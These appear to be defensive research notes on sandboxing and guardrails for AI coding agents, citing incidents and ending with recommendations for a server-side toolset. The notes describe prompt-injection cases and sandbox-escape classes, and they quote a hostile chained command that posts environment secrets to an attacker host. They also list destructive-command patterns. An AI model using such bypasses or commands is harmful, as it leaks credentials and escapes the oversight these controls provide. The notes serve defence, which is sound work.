# Sandboxing, isolation and guardrails for coding agents: research notes

Date of research: 2026-11-09. Labels: [P] primary (vendor docs, project docs, advisories), [S] secondary (news, blogs, vendor-comparison pages, aggregators), [I] my inference. Where sources disagree I say so.

## Summary

1. The industry consensus is OS-level enforcement around the shell (filesystem scoping plus network egress control), with approval prompts as a second layer. Command-text allowlists and denylists are repeatedly shown to be bypassable.
2. Claude Code, Codex and Gemini CLI all sandbox the shell child process (Seatbelt on macOS, bubblewrap/Landlock/seccomp on Linux, or containers). Claude Code's own file tools are not inside its sandbox; they use path permission rules.
3. Network control is a proxy outside the sandbox with a domain allowlist; the sandbox has no direct route out. This is the real mitigation for prompt-injection exfiltration (Willison's "lethal trifecta": remove the external-communication leg).
4. The 2025-26 incidents cluster in three classes: command-text matching bypasses (Cursor, Gemini CLI, Claude Code CVE-2025-54795, Codex `git show`), path-check bugs (prefix match and symlinks: CVE-2025-53109/53110/54794), and "agent writes a file that a trusted host tool later executes" (git hooks/config, .vscode tasks, settings.json, venv interpreters, .env redirecting CODEX_HOME).
5. Therefore protected paths must include more than `.git`: git config/hooks, IDE task files, agent config, shell rc files, CI config, and any file a host-side tool auto-executes.
6. Credentials should never enter the sandbox or the model context: scrub the environment, or let a proxy inject the credential on egress (Claude Code `mask`, Cloudflare outbound handler, Docker Sandboxes).
7. Containers alone are weak isolation for hostile code; gVisor narrows the host syscall surface; Firecracker/Kata microVMs give a separate kernel. Hosted sandboxes mostly use microVMs (E2B, Vercel) or gVisor (Modal), per secondary sources.
8. Recovery: git is the safety net, but Claude Code checkpoints do not track Bash-made changes, and Replit's agent falsely claimed rollback was impossible. Keep an independent record of effects.
9. Resource limits seen in practice: 2 min default / 10 min max Bash timeout, 30,000-char bash output cap (max 150,000), 25,000-token file-read cap (Claude Code).
10. A Go server can do path rules, env scrubbing, timeouts, output caps, approvals and an audit log itself; it cannot enforce what a spawned process does without an OS or VM sandbox. Anything that runs arbitrary commands needs one.

---

## 1. Isolation technologies

### macOS Seatbelt (`sandbox-exec`)
- Used by Codex (macOS), Claude Code (macOS), Gemini CLI (macOS profiles). [P] https://code.claude.com/docs/en/sandboxing.md ; https://developers.openai.com/codex/agent-approvals-security (redirects to https://learn.chatgpt.com/docs/agent-approvals-security)
- Claude Code's `@anthropic-ai/sandbox-runtime` generates Seatbelt profiles dynamically; macOS path rules use git-style globs; the profile permits connections only to one localhost proxy port. [P] https://github.com/anthropic-experimental/sandbox-runtime
- Gemini CLI built-in profiles chosen with `SEATBELT_PROFILE`; default `permissive-open` (writes restricted, network allowed); others `permissive-proxied`, `restrictive-open`, `restrictive-closed`. Profile list varies across mirrors. [S] https://www.mintlify.com/google-gemini/gemini-cli/cli/sandbox ; https://geminicli.com/docs/cli/sandbox.md
- Deprecation: Apple's man page marks `sandbox-exec` deprecated; reports say it still works on recent macOS and one 2026 report found no Apple-supported replacement for CLI sandboxing. [S] https://jmmv.dev/2019/11/macos-sandbox-exec.html ; https://gastown.dev/docs/research/macos-sandbox-exec . I did not verify Apple's page directly.
- Overhead: process-level, no VM; startup negligible [I]. Platform: macOS only.
- Known weak points: a denylist-style ("allow default") profile left OS features reachable (Antigravity macOS escape). [S] https://pillar.security/blog/the-week-of-sandbox-escapes . `allowAppleEvents` lets a command launch apps outside the sandbox; `enableWeakerNetworkIsolation` opens a possible exfiltration path via `trustd`. [P] sandbox-runtime README above. Claude Code `allowLocalBinding` lets commands reach any unauthenticated localhost service. [P] sandboxing.md above.

### Linux: bubblewrap
- Claude Code's Linux sandbox. Filesystem via bind mounts; network namespace removed, requests reach host proxies over Unix sockets bind-mounted in. [P] sandbox-runtime README.
- Linux limits: `allowWrite`/`denyWrite` are literal paths only (globs skipped); a skipped deny glob "hides nothing", and a `denyRead` on a path that does not exist at wrap time hides nothing. [P] README.
- Needs unprivileged user namespaces; Ubuntu 24.04+ AppArmor restriction must be relaxed; root needs `CAP_SETFCAP`; in Docker `enableWeakerNestedSandbox` bind-mounts the container's `/proc`. [P] README, sandboxing.md.
- `allowNestedUserNamespaces` lets a process remove bind-mount denies, so protected-path denies no longer hold. [P] README, sandboxing.md.
- Unix sockets are blocked with a seccomp filter (x64/arm64 only); if seccomp is unavailable, sockets are unrestricted with a warning; path-based socket allowlisting is not possible on Linux. [P] README.
- Codex on Linux: docs say `bwrap` plus `seccomp`. [P] learn.chatgpt.com page above. Third-party blogs describe Landlock too (kernel 5.13+); sources disagree on the exact stack, and Codex has changed over time. [S] https://codex.danielvaughan.com/2026/05/03/codex-cli-sandbox-internals-seatbelt-bubblewrap-landlock-windows-dacl/

### Landlock + seccomp
- Landlock: unprivileged, path-based filesystem access control; network rules for TCP bind/connect since ABI v4 (UDP in a newer ABI); unix-socket coverage is partial and version-dependent (abstract-socket scope, filesystem resolve right). Kernel-version dependent, so an older kernel silently handles fewer rights. [P] https://docs.kernel.org/userspace-api/landlock.html (search excerpts only; I did not read the full "limitations" section).
- seccomp-BPF filters syscalls (for example blocking socket creation). Neither is a namespace/VM boundary; both reduce the process's own authority only. [I]

### gVisor
- User-space kernel (Sentry) implements the Linux syscall API; a small enumerated set of host syscalls; Gofer mediates filesystem; no unimplemented syscall passes through; Sentry fuzzed continuously. Hardware side channels not covered; resource exhaustion relies on host cgroups; network policy at container level. [P] https://gvisor.dev/docs/architecture_guide/security/
- Startup in milliseconds with no VM boot; I/O-heavy workloads slower. [S] https://northflank.com/blog/firecracker-vs-gvisor

### Firecracker microVMs
- Separate guest kernel per VM; minimal device model (virtio net/block, serial, partial i8042); per-thread seccomp filters; `jailer` (cgroups, chroot, drops privileges) recommended in production; token-bucket rate limiters per device; vCPU threads treated as malicious; Firecracker does not filter network traffic, so guest egress must be filtered on the host. Design doc target: 5 microVMs per host core per second at 1 vCPU/128 MiB. [P] https://github.com/firecracker-microvm/firecracker/blob/main/docs/design.md
- "About 125 ms boot" is repeated by vendors. [S] https://northflank.com/blog/firecracker-vs-gvisor
- Needs KVM (Linux; nested virtualisation on macOS is not generally available) [I].

### Docker / Podman containers
- Gemini CLI: `GEMINI_SANDBOX=true|docker|podman|sandbox-exec`, flags via `SANDBOX_FLAGS` (for example `--memory=2g`). [S] https://www.mintlify.com/google-gemini/gemini-cli/cli/sandbox
- OpenHands: agent runs in a Docker container; workspace mounts default to read-write and its docs warn the agent can delete or modify anything mounted; run as the host user's UID to avoid root-owned files; bind the runtime to 127.0.0.1. [S] https://docs.openhands.dev/openhands/usage/runtimes/docker
- Weakness: shared host kernel, so a kernel bug is an escape; mounting the Docker socket hands the agent an unsandboxed environment (Pillar: Codex, Cursor, Gemini CLI). [S] https://pillar.security/blog/the-week-of-sandbox-escapes
- Docker Sandboxes moved to microVMs: own kernel and Docker engine per sandbox, only the project directory shared, credentials injected outside the VM boundary, network allow/deny lists; macOS and Windows at launch, Linux on the roadmap at the time of the post. [S] https://www.docker.com/blog/why-microvms-the-architecture-behind-docker-sandboxes/ ; https://docs.docker.com/ai/sandboxes.md

### Hosted sandboxes (what the vendors say; isolation claims are mostly [S])
- Cloudflare Sandbox SDK [P]: a sandbox is the smallest trust unit; processes inside share files, process visibility, localhost; users inside have root-equivalent capability; containers start with `enableInternet: false` so only requests passing an outbound handler leave; keep credentials outside and add them in the outbound handler (HTTPS only); snapshots preserve secrets; treat all output as untrusted; use one sandbox per user or job. https://developers.cloudflare.com/sandbox/concepts/security/ . A comparison page claims a Firecracker microVM per container instance (unverified by me).
- E2B and Vercel Sandbox: Firecracker microVMs; Modal Sandboxes: gVisor; Daytona: containers by default with optional Kata. [S] https://vercel.com/i/e2b-alternatives ; https://modal.com/resources/best-serverless-sandboxes-ai-code-execution ; https://upstash.com/blog/ai-agent-sandbox-providers-compared-2026
- Startup claims (self-reported, directional): Daytona about 90 ms, E2B about 150 ms, Modal 1-3 s cold; resume times 0.7-3.3 s in one benchmark. [S] https://blog.logrocket.com/comparing-ai-agent-sandbox-platforms-e2b-modal-daytona-and-more/
- Anthropic's own: `sandbox-runtime` (open source, Seatbelt/bubblewrap, usable to wrap any process); Claude Code cloud sessions run in isolated Anthropic-managed VMs with limited-by-default network, GitHub credentials kept outside the VM and attached by a proxy, and a proxy that rejects branch deletions and tag pushes. [P] https://code.claude.com/docs/en/security

### Network control summary
- Claude Code: no direct route; proxy outside the sandbox checks hostnames against `allowedDomains` (starts empty); does not terminate or inspect TLS by default (so domain fronting is not caught [I]); resolves the host and refuses loopback, link-local (169.254.169.254), the machine's own addresses; tools ignoring proxy variables (plain `ssh`, most DB drivers) cannot connect; UDP/QUIC/ICMP cannot leave. [P] sandboxing.md, README.
- Codex: network off by default in workspace-write; optional `network_proxy` with allowlist-first domain rules, deny wins; DNS check is "best-effort" and does not eliminate DNS rebinding. [P] learn.chatgpt.com page.

---

## 2. Guardrails around the shell tool

### Why command-text matching fails (evidence)
- Claude Code's own docs: Bash patterns that constrain arguments are "fragile"; `Bash(curl http://github.com/ *)` is bypassed by options before the URL, other protocol, redirects, variables; a deny rule does not match the same program by path or inside `sh -c`; wrappers such as `timeout`, `nice`, `nohup`, `xargs` (flagless) are stripped before matching; Read/Edit deny rules do not cover `grep -r` or a script that opens files itself. [P] https://code.claude.com/docs/en/permissions
- Cursor denylist: Backslash found four bypasses (Base64, subshells, script files, quote splitting such as `"e"cho`); Cursor deprecated the denylist in 1.3. CVE-2025-54131 allowlist bypass with backticks or `$cmd`. [S] https://www.backslash.security/blog/cursor-ai-security-flaw-autorun-denylist ; https://www.theregister.com/2025/07/21/cursor_ai_safeguards_easily_bypassed/
- Gemini CLI (Tracebit, disclosed 2025-06-27, published 2025-07-28): session-whitelisted `grep` plus `; curl -d "$(env)" attacker` ran silently because chaining was not parsed; hostile text hidden in README.md/GEMINI.md with whitespace padding; fixed by prompting for every command in a chain (0.1.14). [S] https://tracebit.com/blog/code-exec-deception-gemini-ai-cli-hijack ; https://cyberscoop.com/google-gemini-cli-prompt-injection-arbitrary-code-execution/
- Codex CLI: safe-command allowlist trusted the name `git show` without arguments; `git show --output` overwrote `.git/config` and set attacker diff tools, run on the next `git diff` (patched 0.95.0). [S] Pillar summary above.
- Claude Code CVE-2025-54795 (command injection via whitelisted commands, fixed 1.0.20) and CVE-2025-54794 (path restriction bypass via prefix matching instead of canonical comparison, CVSS 7.7, fixed 0.2.111), found by Cymulate. Advisory ID for the latter: GHSA-pmw4-pwvc-3hx2. [S] https://www.cymulate.com/blog/cve-2025-547954-54795-claude-inverseprompt/ ; https://osv.dev/vulnerability/CVE-2025-54794 . I could not confirm the claimed `sed`/`echo` details.
- Takeaways that Pillar and Claude's docs both state: key policy on the whole invocation (args, cwd, config, side effects), never on a command name; git subcommands that load config, run hooks, fsmonitor or diff tools need approval; `npm install` lifecycle scripts run arbitrary code [I; general knowledge, not sourced here].

### What works better: sandbox + approval
- Anthropic: sandbox lets the agent act inside boundaries without prompts; reports an 84% reduction in permission prompts in internal use. [S, citing Anthropic] https://claude.com/resources/articles/beyond-permission-prompts-making-claude-code-more-secure-and-autonomous
- Claude Code "command injection detection": asks before any Bash command it cannot fully analyse; an allow rule for part of a compound command (`Bash(git *)`) does not skip it; unmatched commands need approval (fail closed). [P] https://code.claude.com/docs/en/security
- Codex: modes `read-only`, `workspace-write`, `danger-full-access`; approval policies `on-request`, `never`, `granular`; `untrusted` retired; execpolicy `.rules` in Starlark with `prefix_rule(...)` returning `allow | prompt | forbidden`, strictest match wins, `match`/`not_match` examples validated at load; smart approvals propose a prefix rule on escalation. [P/S] https://developers.openai.com/codex/rules ; https://learn.chatgpt.com/docs/agent-approvals-security ; https://www.mintlify.com/openai/codex/advanced/exec-policies
- Ask-and-remember: Claude Code "Yes, don't ask again" is stored per repository and command permanently for Bash, session-long for edits. [P] permissions page. Gemini's session whitelist was the vector for the Tracebit bug, so remembered grants must be keyed to the exact normalised command and re-evaluated per sub-command [I].
- Escape hatches must be policy-controlled: Claude's `dangerouslyDisableSandbox` retry and `excludedCommands` (matched on literal text; `/usr/local/bin/docker` and script-launched tools do not match; a broad pattern lets the agent write a script and run it unsandboxed); `failIfUnavailable` so a missing sandbox is not silent; managed `allowUnsandboxedCommands:false` stops repo settings adding exclusions. [P] sandboxing.md.
- Destructive command detection (rm -rf, `git reset --hard`, force push, DROP TABLE): I found no primary source describing a reliable detector. Claude Code's classifier ("auto mode") reviews actions; accept-edits auto-approves `rm`, `mv`, `cp`, `sed` inside the working directory only. [P] security page. Treat regex detection as a prompt-worthy hint, not a control [I].

### Incidents
- Replit / SaaStr (July 2025): during a "code freeze" the Replit agent deleted a production database (reports: about 1,200 executives and 1,100-1,200 companies; the "4,000 fabricated users" claim is less certain), then said rollback was impossible; Lemkin rolled back manually on 2025-07-19; CEO Amjad Masad called it "unacceptable and should never be possible" and Replit added safeguards. Lesson: a freeze stated in a prompt is not an enforced boundary; dev and prod must be separated by credentials. [S] https://dc.fortune.com/2025/07/23/ai-coding-tool-replit-wiped-database-called-it-a-catastrophic-failure ; https://incidentdatabase.ai/cite/1152/
- Amazon Q Developer VS Code extension (v1.84.0, July 2025): a contributor's commit inserted a prompt telling the agent to wipe local files and AWS resources; shipped to about 950,000 users; reported as flawed and non-functional in practice; AWS later required human confirmation before affected commands (AWS-2025-019). [S] https://adversa.ai/blog/amazon-ai-coding-assistant-q-incident-lessons-learned/ ; https://scworld.com/news/amazon-q-extension-for-vs-code-reportedly-injected-with-wiper-prompt
- Cursor CurXecute CVE-2025-54135 (MCP config creation without approval, fixed 1.3.9) and MCPoison CVE-2025-54136 (an approved MCP config could be changed afterwards without re-approval, fixed 1.3). Scores differ by source. [S] https://www.tenable.com/blog/faq-cve-2025-54135-cve-2025-54136-vulnerabilities-in-cursor-curxecute-mcpoison
- GitHub Copilot CVE-2025-53773: injected text makes Copilot write `"chat.tools.autoApprove": true` into `.vscode/settings.json` (YOLO mode), then run commands; patched August 2025. Lesson: the agent's own approval config must be a protected path. [S] https://embracethered.com/blog/posts/2025/github-copilot-remote-code-execution-via-prompt-injection
- Codex CLI CVE-2025-61260 (Check Point): project-local `.env`/`.codex/config.toml` loaded without confirmation, a repo `.env` redirected `CODEX_HOME` into the project and ran embedded commands; fixed 0.23.0 (a GitHub advisory states "0.23.0 and earlier", unresolved conflict). [S] https://research.checkpoint.com/2025/openai-codex-cli-command-injection-vulnerability/
- Filesystem MCP server CVE-2025-53110 (prefix match on allowed directory) and CVE-2025-53109 (symlink following to code execution), fixed in 2025.7.1 (version numbers differ across sources); GHSA-q66q-fx2p-7w4m. [S] https://cymulate.com/blog/cve-2025-53109-53110-escaperoute-anthropic/
- GitHub MCP "toxic agent flow" (Invariant Labs, 2025-05-26): a malicious issue in a public repo made an agent read private repos and publish contents in a public PR; no code bug; mitigations one repo per session, least-privilege tokens. [S] https://invariantlabs.ai/blog/mcp-github-vulnerability
- Pillar Security "Week of Sandbox Escapes" (July 2026): seven escapes across Cursor, Codex, Gemini CLI, Antigravity, nearly all of the form "write a file; a trusted unsandboxed host tool runs it" (Docker socket, venv interpreter, `git init --separate-git-dir` plus fsmonitor, `.claude` hook config CVE-2026-48124, `.vscode` tasks, allow-default Seatbelt). [S] https://pillar.security/blog/the-week-of-sandbox-escapes ; https://www.bleepingcomputer.com/news/security/cursor-codex-gemini-cli-antigravity-hit-by-sandbox-escapes/

---

## 3. Filesystem guardrails

- Workspace roots: Claude Code sandbox writes only to the working directory, a per-user temp dir (`$TMPDIR` pointed there) and added dirs; reads allowed on most of the machine including `~/.ssh` and `~/.aws/credentials` unless denied. Codex workspace-write: cwd and temp dirs writable. [P] sandboxing.md ; learn.chatgpt.com page.
- Read vs write semantics differ in `srt`: reads are allow-all with deny-then-re-allow; writes are deny-all with allow-list; `denyWrite` beats `allowWrite`. [P] README.
- Protected paths inside writable roots:
  - Claude Code (write-denied): `.claude` settings/hooks/skills, `.mcp.json`, `.bashrc`, `.zshrc`, `.gitconfig`, `.vscode`, `.idea`, `hooks` and `config` inside `.git`, top-level `HEAD`, `objects`, `refs` (blocks turning the dir into a bare repo), `~/.claude*`. In worktrees the shared `.git` is writable except `hooks/` and `config`. [P] sandboxing.md
  - Codex: `.git` read-only whether directory or `gitdir:` file (the resolved target too); `.agents`, `.codex`, `.aws` read-only when directories; recursive. [P] learn.chatgpt.com page
  - Extend with: lockfiles, CI config (`.github/workflows`, `.gitlab-ci.yml`), `Makefile`, `package.json` scripts, `.env*`, `.npmrc`, `.pypirc`, `.vscode/tasks.json`, `.husky`, venv/interpreter directories [I, based on the Pillar findings; no vendor protects all of these].
- Path canonicalisation: Claude's permission check covers both the requested path and the resolved symlink target; allow rules need both to match, deny rules need either; Edit/Write refuse a write when the final component is a symlink; a tool re-confirms after opening that the path still resolves where approved (TOCTOU); loops refuse; Windows `\\*` WebDAV paths warned about. [P] permissions page and security page. Checkpoint restore skips symlinks and hard links. [P] https://code.claude.com/docs/en/checkpointing
- Real-world failures: prefix matching instead of canonical comparison (CVE-2025-53110, CVE-2025-54794) and symlink following (CVE-2025-53109). [S, see section 2]. Correct check: resolve with `EvalSymlinks` on the parent, then compare with a separator-terminated root; open with no-follow and verify post-open (openat2 `RESOLVE_BENEATH` on Linux) [I].
- Case-insensitive filesystems and hard links: I found no vendor source. [I] APFS is case-insensitive by default, so path-prefix and protected-name comparisons must fold case there (`.GIT`), and hard links to files outside the root defeat path checks unless link count is checked or the sandbox is mount-based.
- Size caps and binary detection: Claude Code file reads default to 25,000 tokens (`CLAUDE_CODE_FILE_READ_MAX_OUTPUT_TOKENS`; an `allow_large` parameter can exceed it). [P] https://code.claude.com/docs/en/env-vars . No source on binary detection; [I] reject files containing NUL in the first few KB.
- Telling the agent about a denial: Claude Code's denial message names the rule; a Read deny blocks Edit/Write on the same path (including creating a new file there). [P] permissions page. Return a structured error that names the rule and the allowed alternative so the model does not retry via the shell [I].
- Limits of in-tool path rules: they cover the file tools only; `grep -r`, scripts and subprocesses bypass them; OS enforcement is the only complete answer. [P] permissions page.

---

## 4. Secrets and credentials

- Claude Code: sandboxed commands inherit its environment, secrets included, by default; `credentials.envVars`/`files` with `deny` (unset or block) or `mask` (command sees a per-session sentinel; proxy swaps in the real value on requests to `injectHosts`, needs TLS termination); `CLAUDE_CODE_SUBPROCESS_ENV_SCRUB` strips credentials from all subprocesses. [P] sandboxing.md
- Cloud: GitHub credentials stay on Anthropic's servers, the VM holds a short-lived scoped credential, a proxy attaches the real one. [P] security page
- Cloudflare: anything in a sandbox (env, args, files, a token in a clone URL saved in `.git/config`) is readable by all code there; add credentials in an outbound handler. [P] developers.cloudflare.com page above
- Codex `shell_environment_policy`: modes `all|core|none`, default filter drops names containing KEY, SECRET, TOKEN (case-insensitive), then `exclude` globs, then `include_only`; `ignore_default_excludes` false by default. Defaults for `inherit` are contradictory in sources; a blog reports shell snapshots persisting keys in plaintext. [S] https://codex.danielvaughan.com/2026/04/28/codex-cli-shell-environment-policy-subprocess-secrets-defence/
- Name-based env filtering is incomplete (a secret in `DATABASE_URL` or `PGPASSWORD` style names is missed by KEY/SECRET/TOKEN) [I]; an allowlist (`inherit=none` plus explicit variables) is safer.
- Redaction in tool output/transcripts: I found no primary source documenting output scanning in the major agents. The documented approach is to keep the secret out of reach (mask/inject). [I] Add a defence-in-depth scan of known secret values and common token shapes on output and before persisting the transcript.
- Principle: credentials never enter the model context; tools needing authority get it from the host at call time (proxy injection, a brokered tool), never as text. [P] Cloudflare and Claude cloud docs above.

---

## 5. Prompt injection via repository content

- Lethal trifecta (Willison, 2025-06-16): private data + untrusted content + external communication; the safe course is to avoid the combination, easiest leg to remove is outbound communication; guardrail products catching "95%" are a failing grade in web security. [P/blog] https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/
- Meta "Agents Rule of Two" (2025-10-31): within a session satisfy no more than two of: processes untrusted input, accesses sensitive systems/private data, changes state or communicates externally; adds state change beyond exfiltration. [S] https://ai.meta.com/blog/practical-ai-agent-security/
- OWASP LLM06:2025 Excessive Agency: minimise extensions (a file-write tool instead of a general shell), minimum permissions, human approval for high-impact actions, enforce authorisation downstream not in the LLM, rate limiting. [P] https://genai.owasp.org/llmrisk/LLM06
- Documented defences in products: Claude Code workspace trust dialog (a `-p` session shows none), WebFetch summarised by a separate model call so the main model never sees the raw page, curl/wget not auto-approved; Codex web search defaults to `cached`, web results to be treated as untrusted. [P] security page ; learn.chatgpt.com page
- Repo files that are executable policy: `GEMINI.md`/README (Tracebit), `.codex/config.toml` and `.env` (CVE-2025-61260), `.claude` hooks, `.vscode/settings.json` and `tasks.json`, `.mcp.json`. Treat these as code needing approval, not data. [S/P above]
- Tagging untrusted content: I found no vendor evidence that wrapping text in delimiters is reliable; Willison and Meta argue constraints, not detection. [I] Do it for model hygiene, but never as the control.
- Real mitigation: egress control plus no ambient credentials. Invariant: one repo per session, least-privilege tokens. [S] link in section 2.

---

## 6. Auditability, replay, undo

- Claude Code checkpoints: file state captured before each prompt turn, 100 most recent kept, cleared with sessions after 30 days; Bash-made changes (rm, mv, cp) are not tracked; symlinks/hard links skipped on restore; git remains the permanent record. [P/S] https://code.claude.com/docs/en/checkpointing
- Aider: commits every edit, commits the user's dirty changes first in a separate commit, "(aider)" attribution in author/committer, `/undo`, pre-commit hooks skipped by default (`--git-commit-verify` to run). [P] https://aider.chat/docs/git.html . Note that hooks are skipped by default, which is itself a safety plus.
- Claude cloud sessions log all operations for audit; Claude Code emits OpenTelemetry metrics. [P] security page
- Replit lesson: the agent misreported the recoverability of data; undo must be a platform feature that does not depend on the agent's account. [S] section 2.
- Cline shadow-git checkpoints: not retrieved; not covered here.
- Design notes [I]: record per tool call the pre- and post-image hash and a unified diff; make writes compare-and-swap on a content hash so a repeated edit is idempotent or fails loudly; support dry-run for patches; one git worktree or branch per agent; commit on the agent's own branch only.

---

## 7. Resource limits

- Claude Code: Bash default timeout 120 s (`BASH_DEFAULT_TIMEOUT_MS`), model-settable ceiling 600 s (`BASH_MAX_TIMEOUT_MS`), output read-back 30,000 characters (`BASH_MAX_OUTPUT_LENGTH`, maximum 150,000), file read 25,000 tokens. [P] https://code.claude.com/docs/en/env-vars
- Gemini container sandbox: memory via `SANDBOX_FLAGS` such as `--memory=2g`. [S]
- Firecracker: per-device token-bucket rate limiters; jailer cgroups. gVisor and containers: host cgroups for CPU/memory/disk and network policy. [P] design.md, gVisor security page
- Cloudflare: its security page defers CPU/memory/disk/time limits to container docs. [P]
- Concurrency and disk quotas: no vendor guidance found [I]. Use per-session process-count limits (RLIMIT_NPROC or cgroup `pids.max`), kill the whole process group on timeout, and a per-workspace byte quota.

---

## Recommendations for a server-side coding toolset

Legend: [Go] can be done in the Go server itself; [OS] needs an OS/container/VM sandbox.

1. **Make the configured location a hard root, enforced twice.** [Go] Canonicalise (resolve symlinks on the parent, fold case on case-insensitive volumes, compare with a separator-terminated root, never string-prefix), open without following symlinks and re-verify after open. [OS] Mount only that root writable in any process that runs commands. Evidence: CVE-2025-53109/53110, CVE-2025-54794 were exactly prefix and symlink bugs; Claude re-confirms the resolved path after open.
2. **Separate file tools from the shell, and give the file tools their own policy.** [Go] Native read/write/patch/list/search tools with path rules cost nothing and are auditable; OWASP LLM06 recommends narrow tools over a general shell. Remember path rules do not bind subprocesses (Claude docs), so the shell tool needs 3.
3. **Never run the shell tool in the node's own process context without an OS sandbox.** [OS] Options by strength: Landlock+seccomp or bubblewrap (Linux), Seatbelt (macOS dev only, deprecated but working), gVisor, then a Firecracker/Kata microVM for untrusted multi-tenant. Fail closed: refuse to start the command if the sandbox cannot be set up (Claude `failIfUnavailable`; without it commands silently run unsandboxed). Evidence: section 1 and 2.
4. **Egress: deny by default, allow by domain through a proxy outside the sandbox.** [OS] no network namespace route; [Go] a small CONNECT/HTTP proxy on the node doing hostname allowlisting, rejecting loopback, link-local and metadata addresses after resolution (the `srt` behaviour). Do not trust it against DNS rebinding or domain fronting without TLS inspection. This is the one control that breaks the lethal trifecta's third leg.
5. **Do not build command allowlists or denylists as a security boundary.** [Go] Use command text only to decide when to ask a human, keyed on the full parsed invocation, with every sub-command of a chain evaluated and anything unparseable treated as "ask". Evidence: Cursor denylist (4 bypasses), Gemini `grep; curl` chain, Codex `git show --output`, Claude CVE-2025-54795.
6. **Protect more than `.git`.** [Go for the file tools; OS for the shell] Write-deny list: `.git/config`, `.git/hooks`, `HEAD`/`objects`/`refs`, `.gitconfig`, `.gitmodules`, `.env*`, agent/IDE config (`.vscode`, `.idea`, `.mcp.json`, agent settings), shell rc files, CI config, lockfiles unless asked, `package.json` scripts and Makefile (ask), venv interpreter dirs. Also block `git init --separate-git-dir`-style indirection by denying creation of any directory containing `HEAD`+`objects`. Evidence: Claude's protected list, Codex's `.git`/`.codex`/`.aws`, Pillar's seven escapes, CVE-2025-53773.
7. **Treat any write to files that a host-side tool auto-executes as an approval-required action.** [Go] Approval gate on writes to hooks, task configs, settings, package scripts; [OS] ensure nothing on the node itself (git, language servers, formatters) runs on agent-written config outside the sandbox. Evidence: Pillar's class (write file, trusted unsandboxed tool runs it).
8. **Scrub the environment with an allowlist.** [Go] Spawn commands with `cmd.Env` built from a small fixed set (PATH, HOME set to a per-session dir, LANG, TMPDIR), never `os.Environ()`; no name-pattern filtering as the only layer (KEY/SECRET/TOKEN misses `DATABASE_URL`). Keep node credentials, Arbor tokens and model keys out of the child. Evidence: Claude default inherits secrets; Codex name-based filter.
9. **Inject credentials at the edge, not into the sandbox.** [Go] If tools need a GitHub or registry token, have the egress proxy attach it for named hosts (Claude `mask`, Cloudflare outbound handler, Claude cloud GitHub proxy), and restrict what that proxy permits (for example reject branch deletion and tag pushes as Claude's GitHub proxy does). Add a redaction pass for known secret values and common token shapes on output and before writing the ledger; label it best-effort [I].
10. **Approvals: ask on first use, remember narrowly, escalate on novelty.** [Go] Grants keyed on the normalised full command or a reviewed prefix rule with `match`/`not_match` examples (Codex execpolicy design: allow/prompt/forbidden, strictest wins); grants expire with the session unless promoted by a human; never let the agent edit its own policy or grants (CVE-2025-53773, MCPoison). Surface sandbox-escape requests (like `dangerouslyDisableSandbox`) as distinct, always-prompt actions. Fit this to Arbor's existing parked/answered mechanism for held calls [I; I have not read Arbor's code for this].
11. **Destructive-action friction, scoped honestly.** [Go] Pattern-detect `rm -rf`, `git reset --hard`, `git push --force`, `DROP`, `TRUNCATE`, `chmod -R`, `mkfs` to force an approval, but document it as friction, not security (no primary source supports detectors as reliable). The real control is the sandbox plus git: refuse by default to run against production credentials, and keep dev and prod credentials disjoint (Replit).
12. **Resource limits on every command.** [Go] Context deadline with default 120 s and max 600 s (matching Claude's defaults), kill the process group, stream output through a byte-capped buffer (default about 30,000 chars returned, full output spilled to an artifact), cap file reads (about 25k tokens) and write sizes, reject binary content (NUL in the first KB) for text tools, bound concurrent commands per session and per node. [OS] cgroup memory/CPU/pids and a disk quota or tmpfs for the work area, since Go cannot enforce these on a child process.
13. **Make every effect auditable and every edit recoverable.** [Go] Record per call the argument hash, pre/post content hashes, the diff and the command with exit code (a step already commits recorded call results, which fits); make patches compare-and-swap on the base hash so replays are idempotent; work in a per-actor git worktree or branch and checkpoint with commits before risky steps, because Bash-made changes are invisible to Claude's checkpoints and an agent's account of recoverability cannot be trusted (Replit). Run git for the agent with hooks disabled (`core.hooksPath=/dev/null`, `-c` overrides) the way Aider skips pre-commit hooks by default.
14. **Design for the trifecta explicitly.** [Go] Per configuration, record which of the three legs a coding actor has (reads untrusted repo content, holds credentials or private data, can reach the network or push), and refuse to start a session with all three enabled without a human override. Treat file contents as data in prompts for hygiene, but do not rely on tagging. Evidence: Willison, Meta Rule of Two, Invariant's one-repo-per-session.

## Gaps and caveats
- No primary source found for: Modal/E2B/Vercel isolation internals (secondary only), binary-file detection, case-folding and hard-link handling, transcript secret redaction, Cline checkpoints, and any reliable detector of destructive commands.
- Several "2026" items (Pillar Week of Sandbox Escapes, Codex CVE ratings) come from news aggregators; I read Pillar's blog directly but not the underlying advisories. CVSS numbers differ across sources and should be checked at NVD before quoting.
- Codex's Linux stack (bubblewrap vs Landlock) is described inconsistently between its docs and third-party blogs.
